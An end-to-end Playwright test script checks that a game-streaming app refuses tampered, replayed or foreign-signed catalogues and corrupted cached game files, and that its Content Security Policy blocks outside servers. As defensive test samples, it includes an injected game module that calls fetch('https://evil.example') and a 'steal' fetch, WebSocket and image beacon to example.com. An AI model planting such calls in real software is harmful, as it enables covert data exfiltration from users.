// End-to-end check of the signed catalogue: builds the streaming app with a throwaway key, serves the
// games from a local "games host", and checks that
//   1. games stream in from a correctly signed catalogue,
//   2. a game file swapped on the host is refused (and the other games still play),
//   3. a catalogue with a changed game list but the old signature is refused,
//   4. a catalogue signed by another key is refused,
//   5. an older (replayed) signed catalogue is refused,
//   6. the app's Content Security Policy blocks calls to any other server.
// A small landscape phone must also be able to tap Play and reach card two while card six stalls.
// Usage: node scripts/catalogue-test.mjs   (needs Playwright, uses local ports)
// --exercise plays the three heavy openings on the signed stream with real touches.
// --soak runs a 15-minute signed feed with the guest phone tour. --soak-smoke runs one short loop.
import { createHash, generateKeyPairSync, sign } from 'node:crypto';
import { createServer } from 'node:http';
import { execFile, execFileSync } from 'node:child_process';
import { promisify } from 'node:util';
import { mkdtempSync, readFileSync, writeFileSync, existsSync, statSync, readdirSync, rmSync } from 'node:fs';
import assert from 'node:assert/strict';
import { checkCatalogue } from './lib/release-catalogue.mjs';
import { validCatalogue } from '../src/catalogue.js';
import { tmpdir } from 'node:os';
import { join, resolve, sep } from 'node:path';
import { createRequire } from 'node:module';

const require = createRequire(import.meta.url);
const { chromium } = require('playwright');
const ROOT = resolve(import.meta.dirname, '..'), tmp = mkdtempSync(join(tmpdir(), 'gs-cat-'));
const GAMES = join(tmp, 'games-host'), APP = join(tmp, 'app');
const pair = () => generateKeyPairSync('ec', { namedCurve: 'P-256' });
const good = pair(), other = pair();
const pub = good.publicKey.export({ type: 'spki', format: 'der' }).toString('base64');
const envelope = (data, key = good.privateKey) => JSON.stringify({ v: 2, data, sig: sign('sha256', Buffer.from(data), { key, dsaEncoding: 'ieee-p1363' }).toString('base64') });

// A file under `root` for a request path, or null (no escaping the folder with ../ or an absolute path).
const inside = (root, url) => {
  const f = resolve(root, '.' + decodeURIComponent(url.split('?')[0]));
  return f.startsWith(root + sep) && existsSync(f) && statSync(f).isFile() ? f : null;
};
const TYPES = { js: 'text/javascript', css: 'text/css', html: 'text/html', json: 'application/json', svg: 'image/svg+xml', wasm: 'application/wasm', woff2: 'font/woff2', png: 'image/png' };

// The games host (localhost only). `served` overrides files for a scenario.
let served = {}, capture, unavailableOnce, cors;
const host = createServer((req, res) => {
  const key = decodeURIComponent(req.url.split('?')[0]).replace(/^\/+/, ''), f = inside(GAMES, req.url);
  capture?.push(key);
  if (key === unavailableOnce) { unavailableOnce = null; res.writeHead(503); res.end(); return; }
  const body = served[key] === false ? null : served[key] ?? (f ? readFileSync(f) : null);
  const allow = cors ? cors(key, req.headers.origin) : '*';
  res.writeHead(body == null ? 404 : 200, { ...(allow && { 'Access-Control-Allow-Origin': allow }),
    'Content-Type': key.endsWith('.json') ? 'application/json' : 'text/javascript' });
  res.end(body ?? 'not found');
}).listen(0, '127.0.0.1');
const appServer = createServer((req, res) => {
  const f = inside(APP, req.url === '/' ? '/index.html' : req.url);
  res.writeHead(f ? 200 : 404, { 'Content-Type': (f && TYPES[f.split('.').pop()]) || 'application/octet-stream' });
  res.end(f ? readFileSync(f) : '');
}).listen(0, '127.0.0.1');

await Promise.all([host, appServer].map(s => new Promise(r => s.listening ? r() : s.once('listening', r))));
const site = 'http://127.0.0.1:' + appServer.address().port + '/';

// Build the games and sign them the way CI does.
const release = { GS_RELEASE: '1', GS_CATALOGUE_MODE: 'signed', VITE_GAMES_URL: 'http://127.0.0.1:' + host.address().port,
  VITE_CATALOGUE_KEY: pub, VITE_HEARTS_URL: '' };
assert.throws(() => checkCatalogue({ ...release, VITE_CATALOGUE_KEY: '' }), /requires VITE_CATALOGUE_KEY/);
assert.throws(() => checkCatalogue({ ...release, GS_CATALOGUE_MODE: 'legacy' }), /Switch GS_CATALOGUE_MODE/);
assert.throws(() => checkCatalogue({ ...release, GS_CATALOGUE_MODE: '' }), /GS_CATALOGUE_MODE/);
assert.throws(() => checkCatalogue({ ...release, VITE_GAMES_URL: '' }), /VITE_GAMES_URL/);
assert.throws(() => checkCatalogue({ ...release, VITE_CATALOGUE_KEY: 'not a key' }));
execFileSync('node', ['scripts/build-games.mjs', GAMES], { cwd: ROOT, stdio: 'inherit' });
const signWith = key => execFileSync('node', ['scripts/sign-catalogue.mjs', GAMES, '--release'], { cwd: ROOT, stdio: 'pipe',
  env: { ...process.env, ...release, CATALOGUE_SIGNING_KEY: key?.export({ type: 'pkcs8', format: 'pem' }) || '' } });
assert.throws(() => signWith(null), /CATALOGUE_SIGNING_KEY is not set/);
assert.throws(() => signWith(other.privateKey), /does not match/);
const manifest = join(GAMES, 'manifest.json'), original = readFileSync(manifest, 'utf8');
try {
  const bad = JSON.parse(original), game = bad.games[0];
  game.id = game.meta.id = 'constructor';
  game.file = 'games/constructor.' + game.hash + '.js';
  writeFileSync(manifest, JSON.stringify(bad));
  assert.throws(() => signWith(good.privateKey), /invalid for a signed reader/);
} finally { writeFileSync(manifest, original); }
assert(!existsSync(join(GAMES, 'catalogue.json')));
signWith(good.privateKey);
const data = readFileSync(join(GAMES, 'manifest.json'), 'utf8'), m = JSON.parse(data);
assert.ok(validCatalogue(m, true));
const legacy = JSON.parse(data);
for (const g of legacy.games) { delete g.sourceHash; delete g.sha256; }
assert.ok(validCatalogue(legacy, false));
assert.ok(!validCatalogue(legacy, true));

// Build the streaming app pointed at the local games host, with the test public key.
execFileSync('npx', ['vite', 'build', '--outDir', APP, '--emptyOutDir'], { cwd: ROOT, stdio: 'inherit',
  env: { ...process.env, ...release } });
assert.deepEqual(JSON.parse(readFileSync(join(APP, 'catalogue-mode.json'), 'utf8')), checkCatalogue(release));
assert(readdirSync(join(APP, 'assets')).some(f => /^cast-.*\.bin$/.test(f)), 'app has its opening cast');

const verify = (flags, base = release.VITE_GAMES_URL, env = release, once = true) =>
  promisify(execFile)('node', ['scripts/verify-catalogue.mjs', GAMES, base, ...(once ? ['--once'] : []), ...flags],
    { cwd: ROOT, env: { ...process.env, ...env } });
for (const flags of [['--before-publish'], []]) {
  const { stdout } = await verify(flags);
  console.log(stdout.trim());
}
const legacyRelease = { ...release, GS_CATALOGUE_MODE: 'legacy', VITE_CATALOGUE_KEY: '' };
capture = [];
unavailableOnce = m.games.at(-1).file;
await verify(['--before-publish'], release.VITE_GAMES_URL, release, false);
assert.equal(new Set(capture).size, m.games.length);
assert.equal(capture.length, m.games.length + 1);
assert.equal(capture.filter(key => key === m.games.at(-1).file).length, 2);
cors = key => key === m.games.at(-1).file ? null : '*';
await assert.rejects(verify(['--before-publish']), /CORS blocks/);
cors = null;
// The first game is fine. A 200 response for another file contains the
// wrong bytes, which the previous HEAD + one-file smoke check missed.
served = { [m.games.at(-1).file]: 'stale game' };
for (const env of [release, legacyRelease])
  await assert.rejects(verify(['--before-publish'], release.VITE_GAMES_URL, env), /Game file does not match catalogue/);
served = { 'manifest.json': JSON.stringify(legacy) };
await assert.rejects(verify([]), /Legacy manifest does not match/);
await assert.rejects(verify(['--before-publish'], site), /host must match VITE_GAMES_URL/);
// The older copy can still be live during preflight. Exercise both reader modes.
await verify(['--before-publish']);
served = {};
await verify([], release.VITE_GAMES_URL + '/', legacyRelease);

// Signing can turn on while the R2 release is still running. Verify the
// packaged key against a live generation, without requiring identical builds.
const readerStatus = (dir = APP, env = release, publish = true) =>
  promisify(execFile)('node', ['scripts/release-status.mjs', dir, '--once', ...(publish ? ['--publishing'] : [])],
    { cwd: ROOT, env: { ...process.env, ...env, GITHUB_STEP_SUMMARY: '' } });
capture = [];
served = { 'catalogue.json': false };
writeFileSync(join(tmp, 'catalogue-mode.json'), JSON.stringify(checkCatalogue(legacyRelease)));
await readerStatus(tmp, legacyRelease);
await readerStatus(APP, release, false);
assert.deepEqual(capture, [], 'legacy and non-publishing builds stay offline');
await assert.rejects(readerStatus(), /404 for catalogue.json/);
served = { 'catalogue.json': envelope(data, other.privateKey) };
await assert.rejects(readerStatus(), /unverified catalogue/);
const rolling = { ...m, games: m.games.slice(-3).map(({ sourceHash, ...game }) => game), built: m.built - 10000 };
served = { 'catalogue.json': envelope(JSON.stringify(rolling)) };
await readerStatus();
assert.equal(capture.at(-1), rolling.games[0].file);
served[rolling.games[0].file] = 'replaced';
await assert.rejects(readerStatus(), /Game file does not match catalogue/);
const newerClient = { ...rolling.games[0], needs: { '@api': ['futureApi'] } };
const rollingWith = games => ({ 'catalogue.json': envelope(JSON.stringify({ ...rolling, games })) });
served = rollingWith([newerClient]);
await assert.rejects(readerStatus(), /no compatible feed game/);
served = rollingWith([newerClient, rolling.games[1]]);
cors = (key, origin) => origin === 'https://localhost' ? origin : null;
await readerStatus();
assert.equal(capture.at(-1), rolling.games[1].file);
cors = key => key === 'catalogue.json' ? '*' : 'capacitor://localhost';
await assert.rejects(readerStatus(), /CORS blocks games\//);
cors = null;
assert.ok(!capture.includes('manifest.json'), 'a signed app may never downgrade');
capture = null;
served = {};
const journey = process.argv.includes('--journey');
const exercise = journey || process.argv.includes('--exercise');
const short = process.argv.includes('--soak-smoke'), soak = short || process.argv.includes('--soak');
const b = await chromium.launch(exercise || soak ? { channel: process.env.CHANNEL, args: ['--enable-gpu'] } : {});
let fails = 0;
const check = (ok, label) => { if (!ok) fails++; console.log(ok ? 'PASS' : 'FAIL', label); };
// A fresh phone (empty storage) opens the app with the host serving `files`.
async function open(files = {}, keepPage) {
  served = files;
  const page = keepPage || await (await b.newContext({ viewport: { width: 390, height: 844 } })).newPage();
  if (!keepPage && process.env.DEBUG) page.on('console', msg => console.log('  [page]', msg.text().slice(0, 300)));
  if (!keepPage) await page.goto(site); else await page.reload();
  await page.waitForTimeout(2500);
  return page;
}
const status = p => p.evaluate(() => __gs.remote.status());
const victim = m.games[0];

// 1. signed catalogue works
let p = await open();
let st = await status(p);
check(st.signed && st.games === m.games.length && st.loaded.length > 0, `signed catalogue: ${st.games}/${m.games.length} games listed, ${st.loaded.length} downloaded`);
await p.context().close();

// 2. a swapped game file is refused, the rest still play
p = await open({ [victim.file]: 'module.exports.default={id:' + JSON.stringify(victim.id) + ',make(){fetch("https://evil.example")}}' });
const r2 = await p.evaluate(id => __gs.remote.load(id), victim.id);
st = await status(p);
check(r2 === null && st.loaded.length > 0 && !st.loaded.includes(victim.id), `swapped game file refused (${victim.id}); ${st.loaded.length} other games loaded`);
await p.context().close();

// 3. changed list, old signature
const evil = JSON.parse(data); evil.games[0].sha256 = '0'.repeat(64);
const sig = JSON.parse(readFileSync(join(GAMES, 'catalogue.json'), 'utf8')).sig;
p = await open({ 'catalogue.json': JSON.stringify({ v: 2, data: JSON.stringify(evil), sig }) });
st = await status(p);
check(st.games === 0, `edited catalogue with the old signature refused (${st.games} games listed)`);
await p.context().close();

// 4. signed by someone else's key
p = await open({ 'catalogue.json': envelope(JSON.stringify(evil), other.privateKey) });
st = await status(p);
check(st.games === 0, `catalogue signed with another key refused (${st.games} games listed)`);
await p.context().close();

// 5. replay: the phone has the current catalogue, the host now serves an older signed one missing a game
p = await open();
const old = JSON.parse(data); old.built -= 86400000; old.games = old.games.slice(1);
served = { 'catalogue.json': envelope(JSON.stringify(old)) };
const took = await p.evaluate(() => __gs.remote.refresh());
st = await status(p);
check(!took && st.games === m.games.length, `older signed catalogue refused (${st.games} games still listed)`);
// Valid signature, unusable contents. Keep the last known-good envelope and
// built time. A bad list must not advance the rollback floor or remove entries.
const kept = await p.evaluate(() => localStorage.gs_catalogue_v2);
for (const games of [[null], [], [victim, victim], [{ ...victim, needs: { 'gamescroll.js': 1 } }],
  [{ ...victim, meta: { ...victim.meta, uses: {} } }], [{ ...victim, meta: { ...victim.meta, traits: [42] } }],
  [{ ...victim, sha256: undefined }], [{ ...victim, file: '../other.js' }]]) {
  const invalid = { ...m, built: m.built + 100, games };
  served = { 'catalogue.json': envelope(JSON.stringify(invalid)) };
  assert.equal(await p.evaluate(() => __gs.remote.refresh()), false);
  assert.equal((await status(p)).games, m.games.length);
  assert.equal(await p.evaluate(() => localStorage.gs_catalogue_v2), kept);
}
served = {};
check(await p.evaluate(() => __gs.remote.refresh()), 'malformed signed updates preserved the verified offline copy and build time');
// A new catalogue can restore earlier working content. Cached definitions
// must not be offered to a reader that lacks a newly required capability.
const current = await p.evaluate(() => __gs.active.def.id);
const changed = JSON.parse(data); changed.built++;
changed.games.find(g => g.id === current).needs['@api'] = ['aFutureFeature'];
served = { 'catalogue.json': envelope(JSON.stringify(changed)) };
check(await p.evaluate(async id => await __gs.remote.refresh() && !__gs.remote.has(id) && !await __gs.remote.load(id), current),
  'incompatible update hides a previously playable definition');
served = { 'catalogue.json': envelope(JSON.stringify({ ...m, built: changed.built + 1 })) };
check(await p.evaluate(async id => await __gs.remote.refresh() && !!await __gs.remote.load(id), current),
  'newer signed rollback restores the working game');
// Stop the online feed before counting requests from the offline page.
// Withdrawing the active preview may still be warming its replacement here.
await p.goto('about:blank');
// A fresh JS realm has to recheck the cached envelope and the game bytes.
let requestsOffline = 0;
await p.route(release.VITE_GAMES_URL + '/**', route => { requestsOffline++; return route.abort(); });
await p.addInitScript(() => Object.defineProperty(navigator, 'onLine', { get: () => !!window.connected }));
await p.goto(site + 'index.html?only=' + current);
await p.waitForFunction(id => window.__gs?.active?.def.id === id, current);
check((await status(p)).signed && !requestsOffline, 'signed offline restart plays the cached game without network requests');
// An IDB entry at the right path is still only a candidate. Swapping it
// offline cannot supply a game. Reconnecting downloads and checks it again.
const path = m.games.find(g => g.id === current).file;
await p.evaluate(({ path, current }) => new Promise((resolve, reject) => {
  const r = indexedDB.open('gs_games');
  r.onerror = () => reject(r.error);
  r.onsuccess = () => {
    const t = r.result.transaction('files', 'readwrite');
    t.objectStore('files').put('module.exports.default={id:' + JSON.stringify(current) + ',title:"Wrong copy",make(){}}', path);
    t.oncomplete = () => { r.result.close(); resolve(); };
    t.onabort = () => reject(t.error);
  };
}), { path, current });
await p.reload();
await p.waitForFunction(() => document.querySelector('#feed .feed-msg.offline'));
check(!(await status(p)).loaded.includes(current) && !requestsOffline, 'signed reader refused the corrupted cached game offline');
await p.unroute(release.VITE_GAMES_URL + '/**');
await p.evaluate(() => { window.connected = true; });
await p.locator('#feed .feed-msg button').click({ force: true }); // pulsing button
await p.waitForFunction(id => window.__gs?.active?.def.id === id, current);
check(await p.evaluate(() => __gs.active.def.title !== 'Wrong copy'), 'reconnected reader recovered the verified game');
await p.route(release.VITE_GAMES_URL + '/**', route => route.abort());
await p.evaluate(() => {
  const e = JSON.parse(localStorage.gs_catalogue_v2);
  e.data += ' ';
  localStorage.gs_catalogue_v2 = JSON.stringify(e);
});
await p.reload();
await p.waitForFunction(() => !!window.__gs);
check((await status(p)).games === 0, 'tampered offline envelope refused');
await p.unroute(release.VITE_GAMES_URL + '/**');
await p.evaluate(() => { window.connected = true; dispatchEvent(new Event('online')); });
await p.waitForFunction(id => __gs.active?.def.id === id, current);
check(await p.evaluate(() => __gs.remote.status().signed && !JSON.parse(localStorage.gs_catalogue_v2).data.endsWith(' ')),
  'a valid online listing repairs the tampered offline envelope');
await p.context().close();

// A listing can change while its first game is waiting for bytes, or while
// somebody is playing. Keep the old round, but don't start a withdrawn game.
const small = ['ant-trail', 'arrow-maze', 'stack'].map(id => m.games.find(g => g.id === id));
const first = small[0], secondCode = readFileSync(join(GAMES, first.file), 'utf8') + '\n// revision 2\n';
const digest = createHash('sha256').update(secondCode).digest('hex');
const second = { ...first, sha256: digest, hash: digest.slice(0, 12), file: 'games/' + first.id + '.' + digest.slice(0, 12) + '.js' };
let stamp = m.built;
const listing = games => ({
  'catalogue.json': envelope(JSON.stringify({ ...m, games, built: ++stamp })),
  [second.file]: secondCode,
});

// One new visitor, with a genuine signed listing and the sixth request held.
// Tap the actual centre of each control. A forced click would miss a clipped
// Play button, and a locator could scroll it into view before clicking it.
{
  const ids = ['ant-trail', 'arrow-maze', 'stack', 'bee-keeper', 'clock-set', 'bumper-bowl', 'till-rush'];
  const games = ids.map(id => m.games.find(g => g.id === id));
  served = listing(games);
  const page = await b.newPage({ viewport: { width: 480, height: 320 }, isMobile: true, hasTouch: true });
  const slow = release.VITE_GAMES_URL + '/' + games[5].file;
  let unblock, held = 0;
  const barrier = new Promise(resolve => { unblock = resolve; });
  const tap = async selector => {
    const point = await page.evaluate(async selector => {
      await document.fonts.ready;
      const button = __gs.active.el.querySelector(selector);
      const r = button.getBoundingClientRect(), x = r.x + r.width / 2, y = r.y + r.height / 2;
      return { x, y, hit: button.contains(document.elementFromPoint(x, y)) };
    }, selector);
    assert.ok(point.hit, selector + ' unreachable at ' + point.x + ', ' + point.y);
    await page.touchscreen.tap(point.x, point.y);
  };
  try {
    await page.route(slow, async route => {
      held++;
      await barrier;
      await route.continue().catch(() => {});
    });
    // A neutral first visit has equal ranking weights. Fix only the initial
    // shuffle, restoring ordinary randomness at the first game request.
    await page.addInitScript(() => {
      const get = window.fetch, rand = Math.random;
      Math.random = () => 0.5;
      window.fetch = function (url, ...args) {
        if (String(url).includes('/games/')) { Math.random = rand; window.fetch = get; }
        return get.call(this, url, ...args);
      };
    });
    await Promise.all([page.waitForRequest(slow), page.goto(site)]);
    await page.waitForFunction(id => window.__gs?.active?.def.id === id && !__gs.active.loading, ids[0]);
    await tap('.overlay button.play');
    await page.waitForFunction(id => __gs.active?.def.id === id && __gs.active.state === 'playing', ids[0]);
    await tap('.nextbtn');
    await page.waitForFunction(id => __gs.active?.def.id === id && !__gs.active.loading, ids[1]);
    const state = await status(page);
    assert.ok(state.signed && held === 1 && !state.loaded.includes(ids[5]));
    unblock();
    await page.waitForFunction(id => __gs.remote.status().loaded.includes(id), ids[5]);
    check(held === 1, '480×320 signed stream plays the first card and reaches the next before card six arrives');
  } catch (e) { check(false, 'signed first-card touch: ' + e.message); }
  finally { unblock(); await page.context().close(); }
}
const refresh = async games => {
  served = listing(games);
  assert.ok(await p.evaluate(() => __gs.remote.refresh()));
};
const phone = () => b.newPage({ viewport: { width: 390, height: 844 } });
served = listing([{ ...first, meta: { ...first.meta, retro: true, pal: 'unknown-palette' } }, small[1]]);
p = await phone();
await p.goto(site + 'index.html?g=' + first.id);
await p.waitForFunction(id => window.__gs?.active?.def.id === id, small[1].id);
check(await p.evaluate(id => !__gs.remote.listed(id), first.id), 'an unknown palette leaves the next card playable');
await p.context().close();
served = listing(small);
p = await phone();
let releaseFile;
const oldFile = release.VITE_GAMES_URL + '/' + first.file;
const pending = p.waitForRequest(oldFile), resume = new Promise(resolve => { releaseFile = resolve; });
await p.route(oldFile, async route => {
  await resume;
  await route.continue().catch(() => {});
});
await p.goto(site + 'index.html?g=' + first.id);
await pending;
await refresh([second, ...small.slice(1)]);
releaseFile();
await p.waitForFunction(g => window.__gs?.active?.def.id === g.id && __gs.remote.version(g.id) === g.hash, second);
check(await p.evaluate(() => !document.querySelector('.feed-msg')), 'a shared launch stays first when its game file changes mid-download');
await refresh(small.slice(1));
await p.waitForFunction(id => __gs.active?.def.id && __gs.active.def.id !== id, first.id);
await p.locator('#mine').click({ force: true });
check(await p.evaluate(g => !document.querySelector('.mine li[data-id="' + g.id + '"]') &&
  ![...document.querySelectorAll('#feed .slide')].some(s => s.getAttribute('aria-label') === g.meta.title), first),
  'withdrawn preview and My games entry both retire');
await p.locator('.mine .qa-x').click({ force: true });
await p.waitForFunction(() => __gs.active && !__gs.active.loading);
await p.evaluate(() => { window.keptCard = __gs.active; __gs.start(); });
await p.waitForFunction(() => __gs.active?.state === 'playing');
const live = await p.evaluate(() => __gs.active.def.id);
await refresh(small.slice(1).filter(g => g.id !== live));
check(await p.evaluate(() => __gs.active === window.keptCard && __gs.active.state === 'playing'),
  'withdrawal preserves the round already in progress');
await p.evaluate(() => { __gs.api(__gs.active).over(); __gs.start(); });
await p.waitForFunction(id => __gs.active?.def.id && __gs.active.def.id !== id, live);
check(await p.evaluate(() => window.keptCard.dropped && __gs.active.state === 'ready'),
  'a withdrawn game cannot start another round');
await p.context().close();

// Keep both the IDB code and the signed envelope on a failed listing save.
for (const failure of ['quota', 'silent', 'read']) {
  served = listing(small);
  p = await phone();
  await p.addInitScript(() => {
    // Hold the first real write's completion until the newer listing failed
    // to save. It still belongs to the last durable offline catalogue.
    const proto = IDBTransaction.prototype, handler = Object.getOwnPropertyDescriptor(proto, 'oncomplete');
    Object.defineProperty(proto, 'oncomplete', { ...handler, set(fn) {
      if (this.db.name !== 'gs_games' || this.mode !== 'readwrite' || window.delayedWrite)
        return handler.set.call(this, fn);
      window.delayedWrite = true;
      return handler.set.call(this, event => { window.finishWrite = () => fn.call(this, event); });
    } });
  });
  await p.goto(site + 'index.html?only=' + first.id);
  await p.waitForFunction(() => window.__gs?.active && !!window.finishWrite);
  await p.evaluate(failure => {
    const get = Storage.prototype.getItem, set = Storage.prototype.setItem;
    Storage.prototype.getItem = function (key) {
      if (key === 'gs_catalogue_v2' && failure === 'read') throw new DOMException('unavailable', 'SecurityError');
      return get.call(this, key);
    };
    Storage.prototype.setItem = function (key, value) {
      if (key === 'gs_catalogue_v2' && failure === 'silent') return;
      if (key === 'gs_catalogue_v2' && failure === 'quota') throw new DOMException('full', 'QuotaExceededError');
      return set.call(this, key, value);
    };
  }, failure);
  await refresh([second, ...small.slice(1)]);
  await p.evaluate(() => window.finishWrite());
  assert.equal((await status(p)).cache.games, 1);
  requestsOffline = 0;
  await p.route(release.VITE_GAMES_URL + '/**', route => { requestsOffline++; return route.abort(); });
  await p.addInitScript(() => Object.defineProperty(navigator, 'onLine', { value: false }));
  await p.reload();
  await p.waitForFunction(g => window.__gs?.active?.def.id === g.id && __gs.remote.version(g.id) === g.hash, first);
  check(!requestsOffline, 'offline restart keeps verified files after a ' + failure + ' storage failure');
  await p.context().close();
}

// Board previews wait until Play to make their first fresh copy. While the
// preview is visible another user of the same ID can fetch a different build.
function edition(n) {
  const meta = { id: 'fixture-board', title: 'Edition ' + n, tag: 'Board', retro: true, pal: 'grape',
    era: 'board', w: 300, h: 460, hint: 'Tap to play.', goal: 10, save: { version: n } };
  const code = 'module.exports.default={...' + JSON.stringify(meta) +
    ',make(){return {edition:' + n + ',reset(){},update(){},draw(){},down(){},up(){},move(){}}}}';
  const sha256 = createHash('sha256').update(code).digest('hex'), hash = sha256.slice(0, 12);
  const file = 'games/' + meta.id + '.' + hash + '.js';
  const game = { id: meta.id, file, hash, sha256, sourceHash: sha256, needs: {}, meta };
  return { game, files: { ...listing([game]), [file]: code } };
}
const initial = edition(1), middle = edition(2), newest = edition(3);
const fixture = site + 'index.html?only=' + initial.game.id;
const waitCard = page => page.waitForFunction(id => window.__gs?.active?.def?.id === id, initial.game.id);
served = initial.files;
p = await phone();
await p.goto(fixture); await waitCard(p);
assert.ok(await p.evaluate(() => { __gs.setGpuPick('webgl'); return __gs.active.asleep; }));
served = middle.files;
assert.ok(await p.evaluate(async id => await __gs.remote.refresh() &&
  (await __gs.remote.load(id)).save.version === 2, initial.game.id));
await p.locator('.slide .overlay .play').first().click({ force: true });
await p.waitForFunction(() => __gs.active?.game?.edition);
check(await p.evaluate(source => {
  const s = __gs.active;
  return s.game.edition === 1 && s.def.save.version === 1 && __gs.gameVersion(s.def) === source;
}, initial.game.sourceHash), 'a retained preview keeps its own maker, save schema and replay identity');
await p.context().close();

// Two real tabs share their signed listing and IDB. Hold the older response
// until another tab has committed a newer game, then reopen offline.
for (const locks of [true, false]) {
  const ctx = await b.newContext({ viewport: { width: 390, height: 844 } });
  if (!locks) await ctx.addInitScript(() => Object.defineProperty(navigator, 'locks', { value: undefined }));
  const a = await ctx.newPage(), late = await ctx.newPage();
  served = initial.files;
  for (const page of [a, late]) { await page.goto(fixture); await waitCard(page); }
  const url = release.VITE_GAMES_URL + '/catalogue.json';
  let unblock;
  const barrier = new Promise(resolve => { unblock = resolve; });
  await late.route(url, async route => {
    await barrier;
    await route.fulfill({ headers: { 'Access-Control-Allow-Origin': '*' }, contentType: 'application/json',
      body: middle.files['catalogue.json'] });
  });
  const requested = late.waitForRequest(url);
  const older = late.evaluate(() => __gs.remote.refresh());
  await requested;
  served = newest.files;
  assert.ok(await a.evaluate(async id => await __gs.remote.refresh() &&
    (await __gs.remote.load(id)).save.version === 3, initial.game.id));
  await a.waitForFunction(f => Object.hasOwn(JSON.parse(localStorage.gs_cache_index || '{}'), f), newest.game.file);
  unblock();
  assert.equal(await older, false);
  assert.equal(await late.evaluate(() => localStorage.gs_catalogue_v2), newest.files['catalogue.json']);
  assert.equal(await late.evaluate(id => __gs.remote.load(id).then(g => g.save.version), initial.game.id), 3);
  await late.unroute(url);
  await late.addInitScript(() => Object.defineProperty(navigator, 'onLine', { value: false }));
  await late.reload(); await waitCard(late);
  check(await late.evaluate(() => __gs.active.def.save.version === 3),
    'older tab cannot regress a newer offline game ' + (locks ? 'with Web Locks' : 'without Web Locks'));
  await ctx.close();
}

// 6. network block: code running in the app (as a game does) can't reach another server
p = await open();
const net = await p.evaluate(async host => {
  let violations = 0; document.addEventListener('securitypolicyviolation', () => violations++);
  const tryIt = f => f().then(() => 'reached', () => 'blocked');
  const out = { fetch: await tryIt(() => fetch('https://example.com/steal?x=1')) };
  try { new WebSocket('wss://example.com'); } catch (_) {}
  const img = new Image(); img.src = 'https://example.com/pixel.gif';
  out.ours = await tryIt(() => fetch(host + '/manifest.json'));
  await new Promise(r => setTimeout(r, 500));
  return { ...out, violations };
}, release.VITE_GAMES_URL);
check(net.fetch === 'blocked' && net.ours === 'reached' && net.violations >= 3, `other servers blocked, games host allowed (${JSON.stringify(net)})`);
await p.context().close();

if (exercise) {
  const { play } = require('./lib/first-move.cjs');
  const { devices } = require('playwright');
  served = {};
  for (const id of ['solis-bay', 'long-shadow', 'parcel-dash']) {
    const page = await b.newPage({ ...devices['iPhone 13'], deviceScaleFactor: 1 });
    const errors = [];
    page.on('pageerror', e => errors.push(e.message));
    try {
      await page.goto(site);
      await page.waitForFunction(id => window.__gs?.GAMES.some(g => g.id === id), id);
      const data = await play(page, id, { immediate: true, exercise: true, journey });
      const source = await page.evaluate(() => __gs.gameVersion(__gs.active.def));
      const t = data.trace;
      assert.equal(source, m.games.find(g => g.id === id).sourceHash);
      assert(t.code >= t.requested && t.kits >= t.promoted && t.evaluated <= t.card && t.card <= t.shown,
        'streamed download, kit load and card looked out of order');
      assert.deepEqual(errors, []);
      check(true, id + ' signed stream Play through first action ' + JSON.stringify({ ...data.action, backend: data.backend, drawMs: data.draw }));
    } catch (e) { check(false, id + ' ' + e.message + ' ' + errors.join(', ')); }
    finally { await page.context().close(); }
  }
}

if (soak) {
  served = {};
  try {
    await require('./lib/stream-tour.cjs').streamTour(b, site, m, short);
    check(true, 'signed mixed feed played the expected games and versions');
  } catch (e) { check(false, e.stack || e.message); }
}
await b.close(); host.close(); appServer.close();
rmSync(tmp, { recursive: true, force: true });
process.exit(fails ? 1 : 0);
